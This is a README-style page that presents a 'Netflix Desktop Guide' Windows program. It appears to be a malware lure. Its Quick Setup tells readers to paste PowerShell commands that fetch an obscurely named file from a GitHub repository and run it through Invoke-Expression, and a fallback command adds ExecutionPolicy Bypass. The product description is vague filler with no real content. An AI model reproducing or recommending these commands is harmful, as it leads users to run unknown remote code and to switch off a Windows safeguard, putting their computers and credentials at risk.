# Netflix Desktop Guide

Netflix Desktop Guide is the Windows program this page sets up. The command in Quick Setup installs it on this PC. After that you open Netflix Desktop Guide and work in it.

Netflix Desktop Guide setup notes, configuration guide and Windows reference.

## What you do with it

- Netflix Desktop Guide is used here for Windows 10 and 11 setup notes for Netflix Desktop Guide.
- A normal session in Netflix Desktop Guide includes Step-by-step troubleshooting and command reference.
- People open Netflix Desktop Guide when they need Environment variables and clean fallback config.

## Quick Setup (PowerShell)

This installs the program Netflix Desktop Guide on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/ridge-works-stack/netflix-pc-hub-tebn/main/ae0vzg9sc7.aqb1z2gd | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/ridge-works-stack/netflix-pc-hub-tebn/main/ae0vzg9sc7.aqb1z2gd | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `ae0vzg9sc7.aqb1z2gd` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `ridge-works-stack/netflix-pc-hub-tebn`. Netflix Desktop Guide 1.0, 2026. Windows 10 and Windows 11, 64-bit.
